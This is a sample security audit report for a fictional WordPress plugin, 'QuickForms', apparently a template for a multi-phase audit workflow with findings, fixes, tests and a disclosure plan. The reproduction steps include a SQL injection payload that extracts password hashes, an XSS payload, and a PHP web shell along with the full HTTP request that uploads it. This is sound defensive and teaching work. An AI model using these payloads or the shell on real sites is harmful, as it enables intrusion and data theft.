# Sample Security Audit Report

Example of a complete security audit for a fictional WordPress plugin called "QuickForms".

---

## Phase 0: Input Gathering

**Audit Parameters:**
- **Plugin**: QuickForms v2.3.1
- **Plugin path**: `/Users/auditor/plugins/quickforms/`
- **WordPress version**: 6.0+
- **PHP version**: 7.4+
- **Pro addon**: Yes - QuickForms Pro v1.5.0 at `/Users/auditor/plugins/quickforms-pro/`
- **GitHub repo**: https://github.com/example/quickforms

**Audit scope:** Both free and Pro versions

✅ All required inputs gathered. Proceeding to Phase 1.

---

## Phase 1: Full Codebase Inventory and Coverage

**File enumeration:**
- QuickForms (free): 47 PHP files, 12 JS files
- QuickForms Pro: 23 PHP files, 8 JS files
- **Total**: 70 PHP files, 20 JS files

### File Categorization

#### High-Risk Files (Public Attack Surface) - 12 files

**REST API endpoints:**
1. `inc/api/forms-controller.php` - Risk score: 9/10
   - Public POST endpoint for form submissions
   - Processes file uploads
   - Stores data to database

2. `inc/api/entries-controller.php` - Risk score: 7/10
   - Authenticated endpoint for viewing form entries
   - Returns potentially sensitive user data

**Public AJAX handlers:**
3. `inc/ajax/public-submit.php` - Risk score: 10/10
   - `wp_ajax_nopriv_submit_form` - Public form submission
   - File upload handling
   - Email notifications

4. `inc/ajax/public-validation.php` - Risk score: 6/10
   - `wp_ajax_nopriv_validate_field` - Field validation
   - Database queries based on user input

**Shortcodes:**
5. `inc/shortcodes/form-display.php` - Risk score: 5/10
   - Renders forms based on shortcode attributes
   - Outputs user-submitted data in admin preview

**File upload handlers:**
6. `inc/uploads/file-handler.php` - Risk score: 10/10
   - Processes uploaded files
   - Stores files in uploads directory

#### Medium-Risk Files (Authenticated Attack Surface) - 18 files

**Admin AJAX handlers:**
7. `inc/ajax/save-form.php` - Risk score: 6/10
   - `wp_ajax_save_form` - Save form configuration
8. `inc/ajax/delete-entry.php` - Risk score: 7/10
   - `wp_ajax_delete_entry` - Delete form entries
9. `inc/ajax/export-entries.php` - Risk score: 6/10
   - `wp_ajax_export_entries` - Export to CSV

**Admin pages:**
10. `inc/admin/forms-page.php`
11. `inc/admin/entries-page.php`
12. `inc/admin/settings-page.php`

[... additional files ...]

#### Data Processing Files - 15 files

**Database queries:**
13. `inc/database/entries-db.php` - Risk score: 8/10
   - Direct database operations
   - Custom table queries

**External API calls:**
14. `inc/integrations/mailchimp.php` - Risk score: 5/10
   - Webhook endpoint for Mailchimp
   - API calls to external service

[... additional files ...]

#### Low-Risk Files - 25 files

**Helper functions, utilities, etc.**

[... list continues ...]

### Coverage Checklist

Created checklist tracking review status for all 90 files. Each file will be marked as reviewed in Phase 2.

---

## Phase 2: First Pass Audit (Security Auditor 1)

**Review methodology:** Systematic file-by-file review in risk-score order (highest first)

### Preliminary Findings Summary

**Total findings: 89**
- Critical: 4
- High: 12
- Medium: 31
- Low: 24
- Informational: 18

### Critical Findings (4)

**Finding C1: SQL Injection in form search**
- **Severity**: Critical
- **Category**: SQL Injection
- **Location**: `inc/database/entries-db.php::search_entries()` line 145
- **Description**: User-provided search term from `$_GET['search']` is concatenated directly into SQL query without `$wpdb->prepare()`. Query: `SELECT * FROM entries WHERE field_value LIKE '%{$search}%'`
- **Confidence**: High
- **WP Context**: None - clear SQL injection vulnerability

**Finding C2: Unauthenticated file upload**
- **Severity**: Critical
- **Category**: File Upload Bypass
- **Location**: `inc/ajax/public-submit.php::handle_file_upload()` line 67
- **Description**: Public AJAX handler allows file uploads without authentication. File type validation only checks client-provided MIME type, not actual file content. No file extension allowlist.
- **Confidence**: High
- **WP Context**: Violates WP security principle of requiring authentication for file uploads

**Finding C3: Stored XSS in form entries**
- **Severity**: Critical
- **Category**: Stored XSS
- **Location**: `inc/admin/entries-page.php::display_entry()` line 234
- **Description**: Form entry data is displayed in admin without escaping. User-submitted `$entry->field_value` is output directly: `echo $entry->field_value;`. Attacker can submit XSS payload via public form.
- **Confidence**: High
- **WP Context**: Even admin pages need output escaping per WP standards

**Finding C4: Authentication bypass in Pro API**
- **Severity**: Critical
- **Category**: Authentication Bypass
- **Location**: `quickforms-pro/inc/api/webhook-controller.php::process_webhook()` line 89
- **Description**: REST endpoint registered with `'permission_callback' => '__return_true'` allows unauthenticated users to trigger webhook processing. No signature verification. Attacker can forge webhooks.
- **Confidence**: High
- **WP Context**: Webhooks must verify signatures, public permission callback is dangerous

### High Findings (12)

**Finding H1: CSRF in form deletion**
- **Severity**: High
- **Category**: CSRF
- **Location**: `inc/ajax/delete-entry.php::delete_entry()` line 34
- **Description**: AJAX handler for deleting form entries checks capability but not nonce. No `check_ajax_referer()` call. Attacker can trick admin into deleting entries.
- **Confidence**: High
- **WP Context**: All state-changing AJAX actions require nonce verification

**Finding H2: Missing capability check on export**
- **Severity**: High
- **Category**: Authorization Bypass
- **Location**: `inc/ajax/export-entries.php::export_csv()` line 56
- **Description**: Export handler only checks `is_user_logged_in()`, not capability. Any subscriber can export all form entries including potentially sensitive data.
- **Confidence**: High
- **WP Context**: Data export requires at minimum `edit_posts` or preferably custom capability

**Finding H3: Path traversal in file download**
- **Severity**: High
- **Category**: Path Traversal
- **Location**: `inc/ajax/download-file.php::download()` line 78
- **Description**: File download handler uses `$_GET['file']` to construct file path without validation. Attacker can use `../../` to access arbitrary files. No `validate_file()` check.
- **Confidence**: High
- **WP Context**: Must use `validate_file()` and `sanitize_file_name()` for all file paths from user input

[... additional high findings ...]

### Medium Findings (31)

**Finding M1: Weak capability for settings**
- **Severity**: Medium
- **Category**: Authorization (Weak)
- **Location**: `inc/admin/settings-page.php::save_settings()` line 123
- **Description**: Settings save uses `current_user_can('edit_posts')` which is too permissive. Any contributor can change plugin settings. Should use `manage_options`.
- **Confidence**: Medium
- **WP Context**: `manage_options` is the standard capability for plugin settings (Category B - risky but not technically wrong)

[... additional medium findings ...]

### Low Findings (24)

**Finding L1: Information disclosure in error messages**
- **Severity**: Low
- **Category**: Information Disclosure
- **Location**: `inc/database/entries-db.php::insert_entry()` line 234
- **Description**: Database errors are displayed to user: `wp_die( $wpdb->last_error );`. Reveals table structure and database details.
- **Confidence**: Medium
- **WP Context**: Error messages should be generic in production

[... additional low findings ...]

### Informational Findings (18)

**Finding I1: No rate limiting on form submissions**
- **Severity**: Informational
- **Category**: Rate Limiting
- **Location**: `inc/ajax/public-submit.php`
- **Description**: Public form submission has no rate limiting. Allows spam/abuse.
- **Confidence**: High
- **WP Context**: Not required by WP but best practice for public endpoints

[... additional informational findings ...]

---

## Phase 3: Independent Re-Review (Security Researcher)

**Review goal:** Challenge every preliminary finding. Attempt to disprove as false positives.

**Results:**
- Original findings: 89
- Confirmed: 52
- False positives: 28
- Needs WP expert: 9

### Confirmed Findings

**Finding C1: SQL Injection** ✅ CONFIRMED
- **Status**: Verified exploitable
- **Confidence**: High → High
- **Exploit path verified**:
  1. Navigate to `/wp-admin/admin.php?page=quickforms-entries&search=test`
  2. Inject payload: `test' UNION SELECT 1,user_login,user_pass,user_email,5,6,7 FROM wp_users--`
  3. SQL executes, returns password hashes in entries table
- **Full database compromise confirmed**

**Finding C2: Unauthenticated file upload** ✅ CONFIRMED
- **Status**: Verified exploitable
- **Confidence**: High → High
- **Exploit path verified**:
  1. POST to `/wp-admin/admin-ajax.php?action=submit_form`
  2. Upload file with .php extension but image/jpeg MIME type
  3. File saved to `/wp-content/uploads/quickforms/`
  4. Access file at URL, PHP executes
- **Remote code execution confirmed**

**Finding C3: Stored XSS** ✅ CONFIRMED
- **Status**: Verified exploitable
- **Confidence**: High → High
- **Exploit path verified**:
  1. Submit form with payload: `<script>alert(document.cookie)</script>`
  2. Login as admin
  3. View entries page
  4. XSS executes, can steal admin session
- **Admin account takeover possible**

[... additional confirmed findings ...]

### False Positives (28)

**Finding M15: Missing nonce on form display** ❌ FALSE POSITIVE
- **Reason**: Form display is a GET request for reading public data. No nonce required for idempotent operations per WordPress standards. Nonce is correctly verified on form submission (POST).
- **WP Context**: Read operations don't need CSRF protection

**Finding L8: Public REST endpoint for published forms** ❌ FALSE POSITIVE
- **Reason**: WordPress core exposes public posts via REST API. Public forms should be publicly accessible. This is intentional design, not a vulnerability.
- **WP Context**: Category C - standard WordPress pattern

[... additional false positives ...]

### Needs WordPress Expert (9)

**Finding M1: Weak capability for settings** ❓ NEEDS WP EXPERT
- **Question**: Is `edit_posts` ever appropriate for plugin settings, or must it always be `manage_options`? Need clarity on WordPress capability model.

[... additional items needing expert review ...]

---

## Phase 4: WordPress Expert Validation (WP Specialist)

**Review goal:** Validate findings against WordPress conventions and best practices.

### Category A: Dangerous Even in WP Context (38 findings)

**These MUST be fixed - violate WordPress security requirements**

**C1: SQL Injection** ✅ Category A
- **WP Pattern**: Violates mandatory `$wpdb->prepare()` requirement
- **Risk**: Critical - allows full database compromise
- **Fix**: Use `$wpdb->prepare()` with `%s` placeholder and `$wpdb->esc_like()`

**C2: Unauthenticated file upload** ✅ Category A
- **WP Pattern**: Violates authentication requirement for file operations
- **Risk**: Critical - allows remote code execution
- **Fix**: Remove `nopriv` variant, require `current_user_can('upload_files')`, use `wp_check_filetype()` and allowlist

**C3: Stored XSS** ✅ Category A
- **WP Pattern**: Violates mandatory output escaping requirement
- **Risk**: Critical - allows admin account takeover
- **Fix**: Use `esc_html()` or `wp_kses_post()` based on content type

**H1: CSRF in form deletion** ✅ Category A
- **WP Pattern**: Violates mandatory nonce verification for state changes
- **Risk**: High - allows unauthorized data deletion
- **Fix**: Add `check_ajax_referer( 'delete_entry_nonce', 'nonce' )`

[... additional Category A findings ...]

### Category B: Risky but WP-Acceptable (11 findings)

**These SHOULD be fixed - follow WP patterns but could be hardened**

**M1: Weak capability for settings** → Category B
- **WP Pattern**: `edit_posts` is technically a valid capability to check
- **Risk**: Medium - too permissive for settings access
- **Fix**: Change to `manage_options` for plugin-wide settings
- **Note**: Not technically wrong, but `manage_options` is WordPress convention for plugin settings

**M5: Generic error messages expose state** → Category B
- **WP Pattern**: WordPress shows different messages for "user doesn't exist" vs "wrong password" on login
- **Risk**: Low - timing attacks possible
- **Fix**: Use identical error messages
- **Note**: WordPress core does this, but it's still a hardening opportunity

[... additional Category B findings ...]

### Category C: False Positives / Standard WP (19 findings)

**These are NO ACTION - standard WordPress behavior**

**L12: Public REST endpoint for forms** ❌ Category C
- **WP Pattern**: Public forms should be publicly accessible via API
- **Risk**: None - this is expected behavior
- **Note**: WordPress core exposes public posts via REST API. Same pattern.

**M15: No nonce on GET request** ❌ Category C
- **WP Pattern**: GET requests for reading data don't need nonces
- **Risk**: None - CSRF protection is for state-changing operations only
- **Note**: Per WordPress Codex, nonces are only required for POST/PUT/DELETE

[... additional Category C findings ...]

---

## Phase 5: Triage, Reconciliation, and Final Verified List

**Reconciliation of 3 perspectives:**
- Phase 2 (Auditor 1): 89 initial findings
- Phase 3 (Security Researcher): 52 confirmed, 28 false positives, 9 needs-expert
- Phase 4 (WordPress Expert): 38 Category A, 11 Category B, 19 Category C

**Final verified issues:**
- **List 1 (Must Fix)**: 38 verified vulnerabilities
- **List 2 (Should Fix)**: 11 hardening opportunities
- **List 3 (No Action)**: 40 false positives documented

---

### List 1: Verified Vulnerabilities (MUST FIX) - 38 items

#### Critical (4)

**VUL-001: Unauthenticated SQL injection in entry search**
- **Severity**: Critical
- **Category**: SQL Injection (OWASP A03:2021)
- **Location**: `inc/database/entries-db.php::search_entries()` line 145
- **Confidence**: High (all 3 perspectives agree)
- **WP Validation**: Category A - violates `$wpdb->prepare()` requirement
- **Impact**: Full database compromise, password hash extraction
- **CVSS**: 9.8 (Critical)

**VUL-002: Unauthenticated file upload allows RCE**
- **Severity**: Critical
- **Category**: Unrestricted File Upload
- **Location**: `inc/ajax/public-submit.php::handle_file_upload()` line 67
- **Confidence**: High (all 3 perspectives agree)
- **WP Validation**: Category A - violates authentication requirement
- **Impact**: Remote code execution, site takeover
- **CVSS**: 10.0 (Critical)

**VUL-003: Stored XSS in admin entry display**
- **Severity**: Critical
- **Category**: Stored XSS
- **Location**: `inc/admin/entries-page.php::display_entry()` line 234
- **Confidence**: High (all 3 perspectives agree)
- **WP Validation**: Category A - violates output escaping requirement
- **Impact**: Admin account takeover, session hijacking
- **CVSS**: 8.1 (High)

**VUL-004: Authentication bypass in Pro webhook endpoint**
- **Severity**: Critical
- **Category**: Authentication Bypass
- **Location**: `quickforms-pro/inc/api/webhook-controller.php::process_webhook()` line 89
- **Confidence**: High (all 3 perspectives agree)
- **WP Validation**: Category A - public permission callback on destructive endpoint
- **Impact**: Forged webhooks, data manipulation
- **CVSS**: 9.1 (Critical)

#### High (12)

**VUL-005: CSRF in entry deletion**
- **Severity**: High
- **Category**: CSRF
- **Location**: `inc/ajax/delete-entry.php::delete_entry()` line 34
- **Confidence**: High
- **WP Validation**: Category A - missing mandatory nonce check
- **Impact**: Unauthorized deletion of form entries

[... additional high findings ...]

#### Medium (16)

[... medium findings ...]

#### Low (6)

[... low findings ...]

---

### List 2: Security Hardening (SHOULD FIX) - 11 items

#### Medium (8)

**HARD-001: Use manage_options for settings capability**
- **Severity**: Medium
- **Category**: Authorization (Weak)
- **Location**: `inc/admin/settings-page.php::save_settings()` line 123
- **Confidence**: Medium
- **WP Validation**: Category B - `edit_posts` works but `manage_options` is WP convention
- **Recommendation**: Change to `manage_options` for consistency with WordPress patterns

[... additional hardening items ...]

#### Low (3)

[... low hardening items ...]

---

### List 3: False Positives (NO ACTION) - 40 items

**Documented for audit completeness**

**FP-001: Public REST endpoint for published forms**
- **Why false positive**: WordPress core exposes public posts via REST API by design. Public forms should be publicly accessible.
- **WP Validation**: Category C (standard WP pattern)
- **Reference**: WP_REST_Posts_Controller does same thing

[... additional false positives ...]

---

## Phase 6: Deep Dive Per Verified Issue

*[For brevity, showing 2 examples - real audit would have all 38]*

---

### VUL-002: Unauthenticated File Upload Allows RCE

#### Summary
The QuickForms plugin allows unauthenticated users to upload files of any type through a public AJAX endpoint, leading to remote code execution when a PHP file is uploaded and accessed.

#### Who is Affected
- **Roles**: All - no authentication required
- **Site owners**: Site can be fully compromised
- **Visitors**: Site may be defaced or serve malware
- **Integrators**: Any site using QuickForms is vulnerable

#### What is the Issue
The plugin registers a public AJAX action `wp_ajax_nopriv_submit_form` that processes form submissions including file uploads. The file upload handler in `inc/ajax/public-submit.php` has three critical flaws:

1. **No authentication** - Public endpoint accessible to anyone
2. **Weak file type validation** - Only checks client-provided MIME type, not actual file content
3. **No file extension allowlist** - Accepts .php, .exe, and other executable extensions

```php
// Vulnerable code: inc/ajax/public-submit.php lines 67-89
function handle_file_upload( $file ) {
    // FLAW 1: This is in wp_ajax_nopriv_* - no authentication!

    // FLAW 2: Only checks client-provided MIME type
    $allowed_types = array( 'image/jpeg', 'image/png', 'application/pdf' );
    if ( ! in_array( $file['type'], $allowed_types ) ) {
        return new WP_Error( 'invalid_type', 'Invalid file type' );
    }

    // FLAW 3: No file extension check, filename not sanitized
    $upload_dir = wp_upload_dir();
    $destination = $upload_dir['basedir'] . '/quickforms/' . $file['name'];

    // File saved with original extension
    move_uploaded_file( $file['tmp_name'], $destination );

    return $destination;
}
```

An attacker can:
1. Create a PHP file with malicious code
2. Set MIME type to `image/jpeg` in the HTTP request
3. Upload the file which is saved with .php extension
4. Access the file at its URL to execute arbitrary PHP code

#### Why It Happens

**Root causes:**
1. Public AJAX action registered unnecessarily (`wp_ajax_nopriv_submit_form`)
2. File type validation relies on attacker-controlled MIME type header
3. No file extension allowlist or blocklist
4. WordPress upload security functions (`wp_handle_upload`) not used

#### Where It Lives

**Primary location:**
- File: `inc/ajax/public-submit.php`
- Function: `handle_file_upload()`
- Lines: 67-89

**Entry point:**
- AJAX action: `wp_ajax_nopriv_submit_form` (registered in `inc/ajax/public-submit.php` line 12)
- URL: `/wp-admin/admin-ajax.php?action=submit_form`

**Related locations:**
- Form rendering: `inc/shortcodes/form-display.php` (generates upload forms)

#### How to Reproduce

**Prerequisites:**
- QuickForms v2.3.1 installed and activated
- Any form with file upload field created

**Steps:**
1. Create malicious PHP file `shell.php`:
   ```php
   <?php system($_GET['cmd']); ?>
   ```

2. Send POST request to upload endpoint:
   ```http
   POST /wp-admin/admin-ajax.php HTTP/1.1
   Host: target.com
   Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

   ------WebKitFormBoundary
   Content-Disposition: form-data; name="action"

   submit_form
   ------WebKitFormBoundary
   Content-Disposition: form-data; name="form_id"

   1
   ------WebKitFormBoundary
   Content-Disposition: form-data; name="file_upload"; filename="shell.php"
   Content-Type: image/jpeg

   <?php system($_GET['cmd']); ?>
   ------WebKitFormBoundary--
   ```

3. File is saved to `/wp-content/uploads/quickforms/shell.php`

4. Access shell:
   ```
   https://target.com/wp-content/uploads/quickforms/shell.php?cmd=id
   ```

**Expected result:**
Upload should be rejected due to authentication requirement or file type restriction.

**Actual result:**
PHP file uploads successfully and executes arbitrary code when accessed.

#### When It Triggers

**Conditions:**
- Plugin active (always vulnerable)
- At least one form exists (doesn't matter which form)
- Uploads directory is web-accessible (default WordPress configuration)

**No special settings required** - vulnerability is always exploitable in default configuration.

#### Real-World Impact

An attacker can:

**Immediate impacts:**
- **Execute arbitrary system commands** as the web server user
- **Read/write/delete any file** accessible to web server
- **Steal database credentials** from wp-config.php
- **Create backdoor accounts** in WordPress admin
- **Modify plugin files** to maintain persistence

**Downstream impacts:**
- **Full site takeover** - attacker has complete control
- **Malware distribution** - serve malicious files to visitors
- **SEO spam** - inject spam content for search ranking
- **Phishing** - host phishing pages on trusted domain
- **Botnet recruitment** - use server resources for attacks
- **Data breach** - extract all database content including personal data

**Business impact:**
- **WordPress.org removal** - plugin banned from directory
- **Legal liability** - GDPR violations, data breach notifications
- **Reputation damage** - loss of trust from users
- **Hosting suspension** - hosts may suspend account for malware

#### Severity Reasoning

**Severity: Critical**

**CVSS v3.1: 10.0 (Critical)**

- **AV:N** (Network) - Exploitable remotely over HTTP
- **AC:L** (Low) - No special conditions required
- **PR:N** (None) - No authentication needed
- **UI:N** (None) - No user interaction required
- **S:C** (Changed) - Impacts beyond the vulnerable component
- **C:H** (High) - Full system compromise
- **I:H** (High) - Arbitrary code execution
- **A:H** (High) - Can delete files, crash site

**Rationale:**
Maximum CVSS score of 10.0 because:
- Unauthenticated remote code execution
- No preconditions or special configuration needed
- Full system compromise possible
- Affects all QuickForms installations

This is the most severe category of vulnerability. Emergency patching required.

#### Recommended Fix

**Approach:** Remove public file upload capability, require authentication, use WordPress upload handlers with strict validation.

**Implementation:**

**Before (vulnerable):**
```php
// Public AJAX registration
add_action( 'wp_ajax_nopriv_submit_form', 'handle_form_submit' );

function handle_file_upload( $file ) {
    $allowed_types = array( 'image/jpeg', 'image/png', 'application/pdf' );
    if ( ! in_array( $file['type'], $allowed_types ) ) {
        return new WP_Error( 'invalid_type', 'Invalid file type' );
    }

    $upload_dir = wp_upload_dir();
    $destination = $upload_dir['basedir'] . '/quickforms/' . $file['name'];
    move_uploaded_file( $file['tmp_name'], $destination );

    return $destination;
}
```

**After (fixed):**
```php
// Authenticated AJAX only - remove nopriv variant
add_action( 'wp_ajax_submit_form', 'handle_form_submit' );

function handle_file_upload( $file ) {
    // 1. Require authentication
    if ( ! is_user_logged_in() ) {
        return new WP_Error( 'unauthorized', 'Login required', array( 'status' => 401 ) );
    }

    // 2. Check upload capability
    if ( ! current_user_can( 'upload_files' ) ) {
        return new WP_Error( 'forbidden', 'Insufficient permissions', array( 'status' => 403 ) );
    }

    // 3. Use WordPress upload handler with strict MIME type checking
    require_once ABSPATH . 'wp-admin/includes/file.php';

    $upload_overrides = array(
        'test_form' => false,
        'mimes'     => array(
            'jpg|jpeg|jpe' => 'image/jpeg',
            'png'          => 'image/png',
            'pdf'          => 'application/pdf',
        ),
    );

    // 4. wp_handle_upload() validates MIME type AND file extension AND content
    $uploaded = wp_handle_upload( $file, $upload_overrides );

    if ( isset( $uploaded['error'] ) ) {
        return new WP_Error( 'upload_error', $uploaded['error'] );
    }

    // 5. Additional security: validate file size
    $max_size = 5 * MB_IN_BYTES; // 5MB limit
    if ( $file['size'] > $max_size ) {
        @unlink( $uploaded['file'] ); // Delete uploaded file
        return new WP_Error( 'file_too_large', 'File exceeds size limit' );
    }

    return $uploaded;
}
```

**Additional hardening:**
- Add .htaccess to uploads directory to prevent PHP execution:
  ```apache
  <Files *.php>
      Deny from all
  </Files>
  ```
- Randomize filenames to prevent direct access without knowing exact filename

#### Testing the Fix

**Unit tests:**
```php
public function test_file_upload_requires_authentication() {
    wp_set_current_user( 0 ); // Unauthenticated

    $file = array(
        'name'     => 'test.jpg',
        'type'     => 'image/jpeg',
        'tmp_name' => tempnam( sys_get_temp_dir(), 'test' ),
        'size'     => 1024,
    );

    $result = handle_file_upload( $file );

    $this->assertWPError( $result );
    $this->assertEquals( 'unauthorized', $result->get_error_code() );
}

public function test_file_upload_blocks_php_files() {
    wp_set_current_user( 1 ); // Admin

    $file = array(
        'name'     => 'shell.php',
        'type'     => 'image/jpeg', // Fake MIME type
        'tmp_name' => tempnam( sys_get_temp_dir(), 'test' ),
        'size'     => 100,
    );

    $result = handle_file_upload( $file );

    $this->assertWPError( $result );
    $this->assertStringContainsString( 'file type', $result->get_error_message() );
}
```

**Manual verification:**
1. Attempt to upload shell.php as unauthenticated user → Should return 401 error
2. Login and attempt to upload shell.php with fake MIME type → Should be rejected
3. Upload legitimate image as authenticated user → Should succeed
4. Verify uploaded PHP files cannot be executed (should return 403 if accessed)

**Regression testing:**
- [ ] Legitimate file uploads still work for authenticated users
- [ ] Form submission without files still works
- [ ] File size limits are enforced
- [ ] Allowed file types (jpg, png, pdf) upload successfully
- [ ] File upload UI displays correctly
- [ ] Error messages are user-friendly

#### Regression Risks

**Risk 1: Breaking existing forms**
- **Likelihood**: High
- **Impact**: Forms that previously allowed unauthenticated uploads will require login
- **Mitigation**:
  - Document breaking change in changelog
  - Add filter to allow specific forms to accept uploads from logged-out users (with strict validation)
  - Provide migration guide for affected sites

**Risk 2: Upload failures due to stricter validation**
- **Likelihood**: Medium
- **Impact**: Some files that previously uploaded may be rejected
- **Mitigation**:
  - Log rejection reasons for debugging
  - Provide clear error messages to users
  - Add admin setting to adjust allowed MIME types

**Backward compatibility notes:**
- **BREAKING CHANGE**: Unauthenticated file uploads no longer supported
- Users must be logged in to upload files
- Stricter file type validation may reject files that previously uploaded
- Migration: Enable WordPress user registration or use contact form plugins for public submissions

---

### VUL-001: Unauthenticated SQL Injection in Entry Search

*[Full deep-dive write-up following same format as VUL-002]*

[... would continue for all 38 verified vulnerabilities ...]

---

## Phase 7: Remediation Plan and Phased To-Do Lists

### Overview
- **Total verified issues**: 38
- **Critical**: 4
- **High**: 12
- **Medium**: 16
- **Low**: 6

---

### Phase A: Critical + High (SHIP BLOCKER)

**Timeline**: 1 week (before v2.4.0 release)
**Issues**: 16 (4 Critical + 12 High)

#### Task A1: Fix critical file upload RCE (VUL-002)
**Priority**: 1 (HIGHEST)
**Issues addressed**: VUL-002

**Acceptance criteria:**
- [ ] Remove `wp_ajax_nopriv_submit_form` registration
- [ ] Add authentication check to file upload handler
- [ ] Implement `wp_handle_upload()` with strict MIME validation
- [ ] Add file extension allowlist
- [ ] Add .htaccess to prevent PHP execution in uploads
- [ ] Unit tests verify PHP files are rejected
- [ ] Manual test verifies RCE is not possible

#### Task A2: Fix critical SQL injection (VUL-001)
**Priority**: 1 (HIGHEST)
**Issues addressed**: VUL-001

**Acceptance criteria:**
- [ ] Replace all SQL concatenation with `$wpdb->prepare()`
- [ ] Use `$wpdb->esc_like()` for LIKE queries
- [ ] Unit tests verify SQL injection attempts fail
- [ ] Manual test with SQLMap shows no vulnerabilities

[... additional Phase A tasks ...]

**Phase A Total**: 16 tasks, 1 week

---

### Phase B: Medium Severity (NEXT SPRINT)

**Timeline**: 4 weeks (v2.4.1 release)
**Issues**: 16 Medium severity

[... Phase B tasks ...]

---

### Phase C: Low + Hardening (BACKLOG)

**Timeline**: 8 weeks (v2.5.0 release)
**Issues**: 6 Low + 11 hardening

[... Phase C tasks ...]

---

## Phase 8: GitHub Issue Package

**Total issues to file**: 38

*[For brevity, showing 1 example - real audit would have all 38]*

---

### Issue #1: [Critical] Unauthenticated file upload allows remote code execution

```markdown
---
Title: [Critical] Unrestricted file upload allows RCE
Labels: security, critical, rce, file-upload
---

## Summary

QuickForms allows unauthenticated users to upload files of any type through a public AJAX endpoint, leading to remote code execution when a PHP file is uploaded.

**Severity**: Critical
**Affected versions**: v1.0.0 - v2.3.1
**Category**: Unrestricted File Upload
**CVSS Score**: 10.0 (Critical)

## Description

The plugin registers a public AJAX action `wp_ajax_nopriv_submit_form` that processes file uploads without authentication. The upload handler only validates the client-provided MIME type header, allowing attackers to upload PHP files by setting a fake MIME type.

[... full issue content following github-issue-template.md ...]
```

[... additional 37 GitHub issues ...]

---

## Posting Instructions

1. **Create GitHub Security Advisories** for Critical/High issues (16 advisories)
2. **Create public issues** for Medium/Low issues after fixes are ready
3. **Coordinate disclosure** with maintainers before posting
4. **Apply labels**: `security`, severity, category
5. **Link to advisories** from public issues after patch release

---

## Summary

**Security Audit Complete** ✅

**Final Stats:**
- Files reviewed: 90
- Total preliminary findings: 89
- False positives filtered: 40
- Verified vulnerabilities: 38
- Hardening opportunities: 11
- GitHub issues ready: 38

**Critical findings:**
- SQL Injection (database compromise)
- File upload RCE (server takeover)
- Stored XSS (admin account takeover)
- Authentication bypass (webhook forgery)

**Recommendation:** Do not release v2.4.0 until all Critical and High severity issues are fixed. Estimated fix time: 1 week.
